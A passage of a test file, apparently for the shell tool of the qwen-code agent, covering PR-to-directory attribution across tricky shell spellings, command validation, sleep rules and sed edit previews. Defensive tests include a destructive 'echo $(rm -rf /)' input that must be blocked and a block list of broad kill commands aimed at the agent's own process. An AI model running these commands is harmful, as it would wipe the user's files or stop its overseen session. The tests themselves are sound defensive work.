        // the moving subshell's directory and must surface the fallback notice.
        mockCreatedPr(77);
        const result = await runShell(
          '(helper() { cd /test/dir/nested && gh pr create --fill; }; helper); cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('ignores a subshell create when the only call site is inside another uncalled function', async () => {
        // Neither helper nor unused is called; the `helper` call inside unused's
        // dormant body is not an executable call site, so helper's create does
        // not execute. The sole executed create is the outer one in the
        // worktree, which keeps its binding with no notice.
        mockCreatedPr(77);
        const result = await runShell(
          '(helper() { cd /test/dir/nested && gh pr create --fill; }; unused() { helper; }); cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('still flags a subshell create when a called wrapper transitively invokes the function', async () => {
        // Control: wrapper IS called, so the `helper` call in its body is an
        // executable call site; helper's create executes in the moving subshell
        // and must surface the fallback notice.
        mockCreatedPr(77);
        const result = await runShell(
          '(helper() { cd /test/dir/nested && gh pr create --fill; }; wrapper() { helper; }; wrapper); cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it.each([
        'git "worktree" add /test/dir/new -b fix/w',
        "git worktree 'add' /test/dir/new -b fix/w",
        '{ git worktree add /test/dir/new -b fix/w; }',
        'if true; then git worktree add /test/dir/new -b fix/w; fi',
        '( git worktree add /test/dir/new -b fix/w )',
      ])('fails closed for a worktree creation spelled %s', async (prefix) => {
        // R3-4: quoted subcommands and wrapped (compound/if/subshell) worktree
        // creation must reach the same fail-closed guard as the plain spelling.
        mockCreatedPr(77);
        const result = await runShell(
          `${prefix} && cd /test/dir/new && gh pr create --fill`,
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('does not stop on a quoted executable that merely names gh pr create', async () => {
        // `'gh; gh pr create'` is a nonexistent quoted program, not gh. Copying
        // the command_name verbatim let the quote-blind gate find a create
        // inside it and stop the walk at launch; the real create in the
        // worktree then went unbound with no notice.
        mockCreatedPr(77);
        await runShell(
          "'gh; gh pr create' 2>/dev/null; cd /test/dir/nested && gh pr create --fill",
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('keeps a quoted same-repo GH_REPO attribution in the worktree', async () => {
        mockCreatedPr(77);
        await runShell(
          "cd /test/dir/nested && GH_REPO='o/r' gh pr create --fill",
          PR_77,
        );
        expect(fetchCurrentBranchPullRequestMock).toHaveBeenCalledWith(
          resolved('/test/dir/nested'),
          expect.any(Object),
        );
        expect(fetchAttributionRepoKeysMock).toHaveBeenCalledWith(
          resolved('/test/dir/nested'),
          expect.any(Object),
        );
        expectBound(77);
      });

      it('gives an explicit repo flag precedence over GH_REPO', async () => {
        mockCreatedPr(77);
        await runShell(
          "cd /test/dir/nested && GH_REPO='other/r' gh pr create --repo o/r --fill",
          PR_77,
        );
        expect(fetchCurrentBranchPullRequestMock).toHaveBeenCalledWith(
          resolved('/test/dir/nested'),
          expect.any(Object),
        );
        expectBound(77);
      });

      it('does not treat GITHUB_REPOSITORY as a gh repo override', async () => {
        mockCreatedPr(77);
        await runShell(
          "cd /test/dir/nested && GITHUB_REPOSITORY='other/r' gh pr create --fill",
          PR_77,
        );
        expect(fetchCurrentBranchPullRequestMock).toHaveBeenCalledWith(
          resolved('/test/dir/nested'),
          expect.any(Object),
        );
        expectBound(77);
      });

      it('accepts a parent repo flag in a fork worktree', async () => {
        // gh attributes fork checkouts to both resolved and parent identities;
        // an explicit parent --repo is still the same attribution family, not
        // a reason to re-point at the launch directory.
        fetchAttributionRepoKeysMock.mockResolvedValue({
          resolved: 'github.com/fork/r',
          parent: 'github.com/o/r',
        });
        mockCreatedPr(77);
        await runShell(
          'cd /test/dir/nested && gh pr create --repo o/r --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('resolves a double-quoted literal path', async () => {
        mockCreatedPr(77);
        await runShell(
          'cd "/test/dir/with space" && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir', 'with space'));
      });

      it('resolves a single-quoted literal path', async () => {
        // tree-sitter spells single quotes as `raw_string`, not `string`.
        // Rejecting it left the ordinary single-quoted spelling of the very
        // command this PR fixes unbound while the double-quoted one worked.
        mockCreatedPr(77);
        await runShell("cd '/test/dir/nested' && gh pr create --fill", PR_77);
        await expectAttributedIn(resolved('/test/dir', 'nested'));
      });

      it('resolves a single-quoted literal path containing a space', async () => {
        mockCreatedPr(77);
        await runShell(
          "cd '/test/dir/with space' && gh pr create --fill",
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir', 'with space'));
      });

      it('ignores a create mentioned inside a quoted argument', async () => {
        // The execution gate splits on separators without tracking quotes, so
        // the printf's raw text contains a segment starting `gh pr create`.
        // Accepting it stopped the walk at the launch directory while the
        // real create ran in the worktree.
        mockCreatedPr(77);
        await runShell(
          "printf 'example; gh pr create' >/dev/null; cd /test/dir/nested && gh pr create --fill",
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir', 'nested'));
      });

      it('ignores a create mentioned inside a quoted assignment value', async () => {
        // Same forgery through the assignment's own value rather than an
        // argument: sanitising arguments alone left this path open.
        mockCreatedPr(77);
        await runShell(
          "X='; gh pr create' printf hi >/dev/null; cd /test/dir/nested && gh pr create --fill",
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir', 'nested'));
      });

      it('still recognises a create carrying an inline credential', async () => {
        // Sanitising must not cost the ordinary inline-token spelling: the
        // assignment has no separator, so it survives as a gate prefix. The
        // credential also has to reach the verification legs, so the env
        // argument is an overlay here rather than the usual undefined.
        mockCreatedPr(77);
        await runShell(
          'cd /test/dir/nested && GH_TOKEN=abc gh pr create --fill',
          PR_77,
        );
        expect(fetchCurrentBranchPullRequestMock).toHaveBeenCalledWith(
          resolved('/test/dir', 'nested'),
          expect.objectContaining({ GH_TOKEN: 'abc' }),
        );
        expectBound(77);
      });

      it('still recognises a create carrying an expanded credential', async () => {
        // Sanitising the assignment to a bare token produced `X gh pr
        // create`, which the gate no longer recognises — so an expanded
        // credential lost a binding the unsanitised text used to make. The
        // assignment shape has to survive; only its value is replaced.
        mockCreatedPr(77);
        await runShell(
          'cd /test/dir/nested && GH_TOKEN=$PR_REVIEW_TEST_TOKEN gh pr create --fill',
          PR_77,
        );
        expect(fetchCurrentBranchPullRequestMock).toHaveBeenCalledWith(
          resolved('/test/dir', 'nested'),
          expect.any(Object),
        );
        expectBound(77);
      });

      it('resolves through a comment between the cd and the create', async () => {
        // tree-sitter keeps the comment as a named child between `&&` and
        // the command. Treating it as a statement consumed the pending
        // operator, so the create looked unproven even though bash runs it
        // under the successful cd.
        mockCreatedPr(77);
        await runShell(
          'cd /test/dir/nested && # create the PR below\ngh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir', 'nested'));
      });

      it('resolves pushd like cd', async () => {
        mockCreatedPr(77);
        await runShell('pushd /test/dir/nested && gh pr create --fill', PR_77);
        await expectAttributedIn(resolved('/test/dir', 'nested'));
      });

      it('ignores a cd after the create', async () => {
        mockCreatedPr(77);
        await runShell(
          'cd /test/dir/nested && gh pr create --fill && cd /elsewhere',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir', 'nested'));
      });

      it('stops at the first create before a || retry tail', async () => {
        mockCreatedPr(77);
        await runShell(`cd /test/dir/nested && ${CREATE_OR_VIEW}`, PR_77);
        await expectAttributedIn(resolved('/test/dir', 'nested'));
      });

      it('does not treat a cd inside a pipeline as moving the directory', async () => {
        // The pipeline arm returns `dir` unchanged because bash runs elements
        // in subshells. With the create OUTSIDE the element, that return value
        // is observable: threading the element's result would attribute in the
        // subshell's directory and lose the launch binding the parent made.
        mockCreatedPr(77);
        const result = await runShell(
          'cd /test/dir/nested | cat && gh pr create --fill',
          PR_77,
        );

        await expectAttributedIn('/test/dir');
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('emits no notice when the command never changes directory', async () => {
        mockCreatedPr(77);
        const result = await runShell('gh pr create --fill', PR_77);
        await expectAttributedIn('/test/dir');
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('emits no notice when the cd lands back on the launch directory', async () => {
        mockCreatedPr(77);
        const result = await runShell(
          'cd /test/dir && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn('/test/dir');
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('normalises a trailing slash in the directory param at the separator arms', async () => {
        // R2-1: `cwd` is the raw directory param, while a literal cd target is
        // joined with path.resolve. A raw compare at `;` would invent a move
        // and emit an actionable-looking notice for a same-directory command.
        // Both gh legs must still receive the parameter exactly as supplied.
        mockCreatedPr(77);
        const result = await runShell(
          'cd /test/dir; gh pr create --fill',
          PR_77,
          0,
          { directory: '/test/dir/' },
        );

        await expectAttributedIn('/test/dir/');
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('emits no notice for a || branch whose left never moves', async () => {
        // The create's execution is conditional, but its directory is not:
        // nothing moved, so it still runs in the launch directory. Calling
        // this opaque would claim a directory change that never happened.
        mockCreatedPr(77);
        const result = await runShell('false || gh pr create --fill', PR_77);
        await expectAttributedIn('/test/dir');
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it.each([
        ['an expansion target', 'cd $WORKTREE && gh pr create --fill'],
        ['a tilde target', 'cd ~/worktree && gh pr create --fill'],
        ['a bare cd', 'cd && gh pr create --fill'],
        ['the previous-directory form', 'cd - && gh pr create --fill'],
        ['a glob target', 'cd /test/dir/* && gh pr create --fill'],
        ['popd', 'cd /test/dir/nested && popd && gh pr create --fill'],
        [
          'a pushd stack rotation',
          'cd /test/dir/nested && pushd +1 && gh pr create --fill',
        ],
        ['a || branch', 'cd /elsewhere || gh pr create --fill'],
        ['an env --chdir wrapper', 'env -C /elsewhere gh pr create --fill'],
        ['a sudo --chdir wrapper', 'sudo -D /elsewhere gh pr create --fill'],
        [
          'a control-flow body that moves',
          'if true; then cd /elsewhere; fi; gh pr create --fill',
        ],
        // eval/source/. run code in THIS shell, so the directory can move
        // without a target appearing anywhere in the command text. Found by
        // the adversarial probe: the create really ran in the worktree while
        // attribution stayed on the launch repo, with no notice at all.
        ['an eval that moves', 'eval "cd /elsewhere" && gh pr create --fill'],
        ['a sourced script', 'source ./move.sh && gh pr create --fill'],
        ['a dot-sourced script', '. ./move.sh && gh pr create --fill'],
        [
          'a function body that evals',
          'f() { eval "$1"; }; f "cd /elsewhere"; gh pr create --fill',
        ],
        // CDPATH reroutes a relative cd through its entries before the
        // working directory, so `cd sub` need not land in ./sub.
        [
          'a CDPATH leading assignment',
          'CDPATH=/elsewhere cd sub && gh pr create --fill',
        ],
        [
          'a CDPATH export',
          'export CDPATH=/elsewhere; cd sub && gh pr create --fill',
        ],
        // A directory may only be carried across `&&`, which proves the cd
        // succeeded. These separators all let the create run while the cd
        // was skipped, failed, or confined to a background subshell — the
        // parent commit bound them and an unconditional fold stopped doing
        // so, which is a regression rather than a coverage gap.
        [
          'a skipped cd before a semicolon',
          'false && cd /test/dir/nested; gh pr create --fill',
        ],
        [
          'a cd that may have failed',
          'cd /test/dir/missing; gh pr create --fill',
        ],
        [
          'a backgrounded cd',
          'cd /test/dir/nested & wait; gh pr create --fill',
        ],
        [
          'a semicolon-separated cd',
          'cd /test/dir/nested; gh pr create --fill',
        ],
        ['a newline-separated cd', 'cd /test/dir/nested\ngh pr create --fill'],
        // `||` is ambiguous in both directions: the right branch runs only
        // when the left failed, so a cd there may never execute. The inner
        // OR-list succeeds through `true`, the outer `&&` then runs the
        // create in the launch directory, and carrying the skipped cd would
        // query the worktree.
        [
          'a cd in the right branch of an OR-list',
          'true || cd /test/dir/nested && gh pr create --fill',
        ],
        // bash pushes without moving for `-n`; and a same-named function
        // shadows the builtin with a no-op, so `cd <wt>` does not move.
        [
          'pushd -n which only pushes the stack',
          'pushd -n /test/dir/nested && gh pr create --fill',
        ],
        [
          'a function that shadows cd',
          'cd() { :; }; cd /test/dir/nested && gh pr create --fill',
        ],
        [
          'a function that shadows gh itself',
          'gh() { command gh "$@"; }; cd /test/dir/nested && gh pr create --fill',
        ],
        [
          'a compound-statement function shadow',
          '{ cd() { :; }; }; cd /test/dir/nested && gh pr create --fill',
        ],
        // R1-1: unmodelled execution contexts can move a different shell (or
        // hide which builtin actually runs), so launch attribution must stay
        // conservative and visible instead of silently resolving nothing.
        [
          'a builtin cd prefix',
          'builtin cd /test/dir/nested && gh pr create --fill',
        ],
        [
          'a command cd prefix',
          'command cd /test/dir/nested && gh pr create --fill',
        ],
        ['a time cd prefix', 'time cd /test/dir/nested && gh pr create --fill'],
        [
          'a command env chdir create',
          'command env -C /elsewhere gh pr create --fill',
        ],
        [
          'a nested shell create',
          'bash -c "cd /test/dir/nested && gh pr create --fill"',
        ],
        [
          'a lastpipe cd',
          'shopt -s lastpipe; echo ok | cd /test/dir/nested; gh pr create --fill',
        ],
        [
          'a DEBUG trap that moves',
          "trap 'cd /test/dir/nested' DEBUG; :; gh pr create --fill",
        ],
        [
          'a worktree created before its snapshot',
          'git worktree add /test/dir/new -b fix/w && cd /test/dir/new && gh pr create --fill',
        ],
      ])('falls back with a notice for %s', async (_label, command) => {
        mockCreatedPr(77);
        const result = await runShell(command, PR_77);
        expectOpaqueFallback(result);
      });

      it('still resolves an absolute cd when CDPATH is set', async () => {
        // CDPATH only affects relative targets; refusing an absolute one
        // would lose a binding the walk can still prove.
        mockCreatedPr(77);
        const result = await runShell(
          'CDPATH=/elsewhere cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir', 'nested'));
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('does not treat executing a script as moving the directory', async () => {
        // `./move.sh` runs in a child shell and cannot move us; only sourcing
        // it can. Flagging execution would emit a notice about a directory
        // change that cannot happen.
        mockCreatedPr(77);
        const result = await runShell(
          'cd /test/dir/nested && ./move.sh && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir', 'nested'));
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('emits no notice when the create failed', async () => {
        const result = await runShell(
          'cd $WORKTREE && gh pr create --fill',
          'error: no commits\n',
          1,
        );
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });
    });
  });

  describe('isCommandAllowed', () => {
    it('should allow a command if no restrictions are provided', async () => {
      (mockConfig.getCoreTools as Mock).mockReturnValue(undefined);
      (mockConfig.getPermissionsDeny as Mock).mockReturnValue(undefined);
      expect((await isCommandAllowed('ls -l', mockConfig)).allowed).toBe(true);
    });

    it('should block a command with command substitution using $()', async () => {
      expect(
        (await isCommandAllowed('echo $(rm -rf /)', mockConfig)).allowed,
      ).toBe(false);
    });
  });

  describe('build', () => {
    const SKILLS_DIR_ERROR =
      'Explicitly running shell commands from within the user skills directory is not allowed. Please use absolute paths for command parameter instead.';
    const validate = (command: string) =>
      shellTool.validateToolParams({ command, is_background: false });

    it('should return an invocation for a valid command', async () => {
      expect(build('ls -l')).toBeDefined();
    });

    it.each<[string, string, Partial<ShellToolParams>, string]>([
      [
        'should throw an error for an empty command',
        ' ',
        {},
        'Command cannot be empty.',
      ],
      [
        'should throw an error for a relative directory path',
        'ls',
        { directory: 'rel/path' },
        'Directory must be an absolute path.',
      ],
      [
        'should throw an error for a directory within the user skills directory',
        'ls',
        { directory: '/test/dir/.qwen/skills/my-skill' },
        SKILLS_DIR_ERROR,
      ],
      [
        'should throw an error for the user skills directory itself',
        'ls',
        { directory: '/test/dir/.qwen/skills' },
        SKILLS_DIR_ERROR,
      ],
      [
        'should resolve directory path before checking user skills directory',
        'ls',
        { directory: '/test/dir/.qwen/skills/../skills/my-skill' },
        SKILLS_DIR_ERROR,
      ],
    ])('%s', async (_title, command, params, message) => {
      expect(() => build(command, params)).toThrow(message);
    });

    it('should mention the intentional sleep escape hatch when blocking sleep', async () => {
      expect(validate('sleep 5')).toContain('intentional-sleep:');
    });

    it('should explain rejected intentional sleep comments', async () => {
      const shortReasonError = validate('sleep 5 # intentional-sleep: wait');
      const overCapError = validate(
        'sleep 601s # intentional-sleep: wait for MCP rate limit reset',
      );

      expect(shortReasonError).toContain('reason is too short');
      expect(shortReasonError).not.toContain('add a trailing comment like');
      expect(overCapError).toContain('foreground sleeps over 10 minutes');
      expect(overCapError).not.toContain('add a trailing comment like');
    });

    it('should omit the Monitor suggestion when Monitor is disabled', async () => {
      (mockConfig.getDisabledTools as Mock).mockReturnValue(
        new Set([ToolNames.MONITOR]),
      );

      const standaloneError = validate('sleep 30');
      expect(standaloneError).toContain('is_background: true');
      expect(standaloneError).not.toContain('Monitor');

      const overCapError = validate(
        'sleep 601s # intentional-sleep: wait for MCP rate limit reset',
      );
      expect(overCapError).toContain('is_background: true');
      expect(overCapError).not.toContain('Monitor');
    });

    it('should suggest Monitor when Monitor is available', async () => {
      expect(validate('sleep 30')).toContain('use the Monitor tool');

      expect(
        validate(
          'sleep 601s # intentional-sleep: wait for MCP rate limit reset',
        ),
      ).toContain('or Monitor');
    });

    it('should allow sleep with a valid intentional sleep comment', async () => {
      expect(
        validate('sleep 5 # intentional-sleep: wait for MCP rate limit reset'),
      ).toBeNull();
    });

    it('should reject broad kill commands that can terminate qwen-code', async () => {
      for (const command of [
        'taskkill /F /IM node.exe',
        'killall node',
        'pkill -f qwen-code',
      ]) {
        expect(() => build(command)).toThrow(
          'Blocked: this command may terminate the running qwen-code process',
        );
      }
    });

    it('should allow targeted process kills', async () => {
      expect(validate('taskkill /PID 1234 /F')).toBeNull();
      expect(validate('kill 1234')).toBeNull();
    });

    it('should guide model to split and use intentional-sleep for sleep chains', async () => {
      const error = validate('sleep 5 && echo ok');

      expect(error).toContain('Split into two calls');
      expect(error).toContain('intentional-sleep:');
      expect(error).toContain('reason');
    });

    it('should return an invocation for a valid absolute directory path', async () => {
      (mockConfig.getWorkspaceContext as Mock).mockReturnValue(
        createMockWorkspaceContext('/test/dir', ['/another/workspace']),
      );
      expect(build('ls', { directory: '/test/dir/subdir' })).toBeDefined();
    });

    it('should include background indicator in description when is_background is true', async () => {
      const invocation = build('npm start', { is_background: true });
      expect(invocation.getDescription()).toContain('[background]');
    });

    it('should not include background indicator in description when is_background is false', async () => {
      expect(build('npm test').getDescription()).not.toContain('[background]');
    });

    describe('is_background parameter coercion', () => {
      it.each([
        ['should accept string "true" as boolean true', 'npm run dev', 'true'],
        [
          'should accept string "false" as boolean false',
          'npm run build',
          'false',
        ],
        ['should accept string "True" as boolean true', 'npm run dev', 'True'],
        [
          'should accept string "False" as boolean false',
          'npm run build',
          'False',
        ],
      ])('%s', async (_title, command, flag) => {
        const invocation = build(command, {
          is_background: flag as unknown as boolean,
        });
        expect(invocation).toBeDefined();
        if (flag.toLowerCase() === 'true') {
          expect(invocation.getDescription()).toContain('[background]');
        } else {
          expect(invocation.getDescription()).not.toContain('[background]');
        }
      });
    });
  });

  describe('execute', () => {
    const mockAbortSignal = new AbortController().signal;

    const resolveShellExecution = (
      result: Partial<ShellExecutionResult> = {},
    ) => {
      resolveExecutionPromise(
        shellResult({
          rawOutput: Buffer.from(result.output || ''),
          output: 'Success',
          ...result,
        }),
      );
    };

    /** Settles the pending spawn with `shellResult(result)`; returns `promise`. */
    const settle = (
      promise: Promise<ToolResult>,
      result: Partial<ShellExecutionResult> = {},
    ) => {
      resolveExecutionPromise(shellResult(result));
      return promise;
    };

    // Runs `command` in the foreground (`params` extend the build), optionally
    // advancing fake time first, then settles it with `result`.
    const runFg = async (
      command: string,
      result: Partial<ShellExecutionResult> = {},
      {
        advanceMs,
        ...params
      }: Partial<ShellToolParams> & { advanceMs?: number } = {},
    ) => {
      const promise = build(command, params).execute(mockAbortSignal);
      if (advanceMs !== undefined) await vi.advanceTimersByTimeAsync(advanceMs);
      resolveShellExecution(result);
      return promise;
    };

    /** Runs `command` in the foreground to a clean exit; returns the command the service spawned. */
    const spawnedCommand = async (
      command: string,
      { waitForSpawn = false } = {},
    ) => {
      const promise = build(command).execute(mockAbortSignal);
      if (waitForSpawn) {
        await vi.waitFor(() =>
          expect(mockShellExecutionService).toHaveBeenCalled(),
        );
      }
      await settle(promise);
      return mockShellExecutionService.mock.calls[0][0] as string;
    };

    // Runs `git commit -m "x"` to exit 0 (with `output`) through the
    // attachCommitAttribution note-failure branch: HEAD moves one commit over
    // one AI-attributed file, then building the note payload throws `message`.
    const commitWithNoteFailure = async (message: string, output = '') => {
      const preSha = 'a'.repeat(40);
      const postSha = 'b'.repeat(40);
      // The note path's git probes go through childProcess.execFile.
      mockExecFile.mockImplementation(
        (
          _file: unknown,
          args: unknown,
          _options: unknown,
          callback: (
            error: Error | null,
            stdout: string,
            stderr: string,
          ) => void,
        ) => {
          const joined = (args as string[]).join(' ');
          const respond =
            joined === 'rev-parse HEAD'
              ? `${postSha}\n`
              : joined.startsWith('rev-list --count')
                ? '1\n'
                : null;
          queueMicrotask(() =>
            respond === null
              ? callback(new Error(`unexpected git call: ${joined}`), '', '')
              : callback(null, respond, ''),
          );
          return { on: vi.fn() };
        },
      );
      // The diff analysis goes through the mocked service: the commit gets
      // the deferred result, runGit probes get canned per-subcommand output.
      const probes: Array<[flag: string, output: string]> = [
        ['rev-parse --verify', `${preSha}\n`],
        ['log -1 --pretty=%P', `${preSha}\n`],
        ['rev-parse --show-toplevel', '/test/dir\n'],
        ['--name-only', 'file.txt\n'],
        ['--name-status', 'M\tfile.txt\n'],
        ['--numstat', '1\t0\tfile.txt\n'],
      ];
      mockShellExecutionService.mockImplementation((cmd: string) => {
        if (cmd.startsWith('git commit')) {
          return {
            pid: 12345,
            result: new Promise<ShellExecutionResult>((resolve) => {
              resolveExecutionPromise = resolve;
            }),
          };
        }
        const probeOutput =
          probes.find(([flag]) => cmd.includes(flag))?.[1] ?? '';
        return {
          pid: 12345,
          result: Promise.resolve(shellResult({ output: probeOutput })),
        };
      });
      // Stub the attribution singleton so the commit has one AI-touched file
      // (the mocked `crypto` breaks the real recordEdit's hashing), then make
      // the note payload build throw so the catch branch warns.
      const attributionService = mockConfig.getCommitAttributionService();
      vi.spyOn(attributionService, 'hasAttributions').mockReturnValue(true);
      vi.spyOn(attributionService, 'matchCommittedFiles').mockReturnValue(
        new Set(['/test/dir/file.txt']),
      );
      vi.spyOn(attributionService, 'generateNotePayload').mockImplementation(
        () => {
          throw new Error(message);
        },
      );

      const promise = build('git commit -m "x"').execute(mockAbortSignal);
      await vi.waitFor(() =>
        expect(mockShellExecutionService).toHaveBeenCalled(),
      );
      return settle(promise, { output });
    };

    /** `[title, command, expected]` table rows from a `{ title: command }` map. */
    const rowsOf = <T>(expected: T, rows: Record<string, string>) =>
      Object.entries(rows).map(([title, command]): [string, string, T] => [
        title,
        command,
        expected,
      ]);

    /** Overrides the co-author config (commit and PR attribution on). */
    const setCoAuthor = (name: string, email = 'bot@example.com') =>
      (mockConfig.getGitCoAuthor as Mock).mockReturnValue({
        commit: true,
        pr: true,
        name,
        email,
      });

    const runBg = (command: string) =>
      build(command, { is_background: true }).execute(mockAbortSignal);

    /** Starts `command` in the background, exits it with `result`, and returns its registry entry. */
    const runBgToExit = async (
      command: string,
      result: Partial<ShellExecutionResult> = {},
    ) => {
      await runBg(command);
      const entry = registeredEntry();
      resolveExecutionPromise(shellResult(result));
      // Flush the .then() microtask attached to resultPromise.
      await new Promise((r) => setImmediate(r));
      return entry;
    };

    /** Runs `command` in the foreground and settles it as promoted to the background. */
    const runPromoted = (command: string, pid: number, output = '') => {
      const promise = build(command).execute(mockAbortSignal);
      resolveShellExecution({ output, exitCode: null, promoted: true, pid });
      return promise;
    };

    /** Stubs process.kill (as `true`) until this test finishes. */
    const spyKill = () => {
      const spy = vi.spyOn(process, 'kill').mockImplementation(() => true);
      onTestFinished(() => {
        spy.mockRestore();
      });
      return spy;
    };

    // Installs a write stream for the next open; `finish` fires as soon as
    // awaited (the PR-2.5 settle path waits on it before transitioning).
    const installWriteStream = (overrides: Record<string, Mock> = {}) => {
      const stream = {
        write: vi.fn(),
        end: vi.fn(),
        on: vi.fn(),
        once: vi.fn((event: string, handler: () => void) => {
          if (event === 'finish') handler();
        }),
        ...overrides,
      };
      vi.mocked(fs.createWriteStream).mockReturnValueOnce(
        stream as unknown as fs.WriteStream,
      );
      return stream;
    };

    /** The onSettle hook the foreground run handed to the service. */
    const spawnedOnSettle = () =>
      (
        mockShellExecutionService.mock.calls[0][6] as {
          postPromote: Required<PostPromote>;
        }
      ).postPromote.onSettle;

    // Makes the next spawn resolve as promoted, first handing its post-promote
    // hooks to `onSpawn`; returns a getter for those hooks.
    const mockPromotedSpawn = (
      pid: number,
      output: string,
      onSpawn: (postPromote: PostPromote | undefined) => void = () => {},
    ) => {
      let captured: PostPromote | undefined;
      mockShellExecutionService.mockImplementationOnce((...args: unknown[]) => {
        captured = (args[6] as { postPromote?: PostPromote } | undefined)
          ?.postPromote;
        onSpawn(captured);
        return {
          pid,
          result: Promise.resolve(
            shellResult({ output, exitCode: null, promoted: true, pid }),
          ),
        };
      });
      return () => captured;
    };

    it('declares the raw size unknown when the capture bound discarded output', async () => {
      const output = 'o'.repeat(5_000);
      const clipped = await runFg('yes', {
        output,
        outputCaptureLimitExceeded: true,
      });
      expect(clipped.rawOutputSize).toBeNull();
      expect(clipped.truncatedByProducer).toBe(true);

      // Control: the same body without a discard is still measured, so the
      // null above is the capture bound and not "shell never declares".
      const whole = await runFg('yes', { output });
      expect(whole.rawOutputSize).not.toBeNull();
      expect(whole.truncatedByProducer).toBeUndefined();
    });

    describe('simulated sed edit', () => {
      const expectedSedFilePath = path.resolve('/test/dir', 'file.txt');
      const SED = "sed -i 's/foo/bar/' file.txt";
      const buildSed = (command = SED, params: Partial<ShellToolParams> = {}) =>
        build(command, { directory: '/test/dir', ...params });
      const sedMeta = () => ({
        bom: false,
        encoding: 'utf-8',
        lineEnding: 'lf',
      });
      /** A readTextFile result for the sed target. */
      const sedFile = (content = 'foo\n') => ({ content, _meta: sedMeta() });
      /** The writeTextFile call a simulated sed edit makes. */
      const sedWrite = (content: string) => ({
        path: expectedSedFilePath,
        content,
        toolWriteOrigin: 'shell_sed_edit',
        _meta: sedMeta(),
      });

      /** The confirmation details, asserted to be an edit preview. */
      const editDetails = async (
        invocation: ToolInvocation<ShellToolParams, ToolResult>,
        signal = mockAbortSignal,
      ) => {
        const details = await invocation.getConfirmationDetails(signal);
        expect(details.type).toBe('edit');
        if (details.type !== 'edit') {
          throw new Error('expected edit confirmation');
        }
        return details;
      };

      const confirmSedEdit = async (
        invocation: ToolInvocation<ShellToolParams, ToolResult>,
        signal = mockAbortSignal,
      ) =>
        (await editDetails(invocation, signal)).onConfirm(
          ToolConfirmationOutcome.ProceedOnce,
        );

      /** Answers the confirmation with `outcome` (no preview-type check). */
      const confirmWith = async (
        invocation: ToolInvocation<ShellToolParams, ToolResult>,
        outcome = ToolConfirmationOutcome.ProceedOnce,
        payload?: { newContent: string },
      ) =>
        (await invocation.getConfirmationDetails(mockAbortSignal)).onConfirm(
          outcome,
          payload,
        );

      /** Asserts no shell spawned and no backup or write happened. */
      const expectSedSkipped = () =>
        expectNotCalled(
          mockShellExecutionService,
          mockFileHistoryService.trackEdit,
          mockFileSystemService.writeTextFile,
        );

      /** Builds a sed invocation, accepts its edit preview, and executes it. */
      const applySed = async (command = SED) => {
        const invocation = buildSed(command);
        await confirmSedEdit(invocation);
        return invocation.execute(mockAbortSignal);
      };

      /** Previews `command`, starts executing it, and asserts a raw exec preview. */
      const previewExec = async (command = SED) => {
        const invocation = buildSed(command);
        const details =
          await invocation.getConfirmationDetails(mockAbortSignal);
        const resultPromise = invocation.execute(mockAbortSignal);
        expect(details.type).toBe('exec');
        return { details, resultPromise };
      };

      /** Settles a shell fallback with 'done' and asserts the model sees it. */
      const expectShellDone = async (resultPromise: Promise<ToolResult>) => {
        resolveShellExecution({ output: 'done' });
        expect((await resultPromise).llmContent).toContain(
          'Output (stdout and stderr combined): done',
        );
      };

      it('keeps approved sed edits on the shell path when the host launcher is enabled', async () => {
        const enabled = vi
          .spyOn(launcher, 'executionLauncherEnabled', 'get')
          .mockReturnValue(true);
        try {
          mockFileSystemService.readTextFile.mockResolvedValue(sedFile());
          const invocation = buildSed();
          const details =
            await invocation.getConfirmationDetails(mockAbortSignal);
          expect(details.type).toBe('exec');
          await details.onConfirm(ToolConfirmationOutcome.ProceedOnce);
          const result = invocation.execute(mockAbortSignal);
          expect(mockShellExecutionService).toHaveBeenCalled();
          await expectShellDone(result);
          expect(mockFileSystemService.writeTextFile).not.toHaveBeenCalled();
        } finally {
          enabled.mockRestore();
        }
      });

      it('renders a qualifying sed -i command as an edit confirmation', async () => {
        mockFileSystemService.readTextFile.mockResolvedValue(sedFile());

        const details = await editDetails(buildSed());

        expect(details.filePath).toBe(expectedSedFilePath);
        expect(details.originalContent).toBe('foo\n');
        expect(details.newContent).toBe('bar\n');
        expect(details.hideModify).toBe(true);
        expect(details.fileDiff).toContain('-foo');
        expect(details.fileDiff).toContain('+bar');
      });

      it('falls back to shell execution when sed has no prepared preview', async () => {
        mockFileSystemService.readTextFile.mockResolvedValue(
          sedFile('foo foo\n'),
        );

        const resultPromise = buildSed("sed -i 's/foo/bar/g' file.txt").execute(
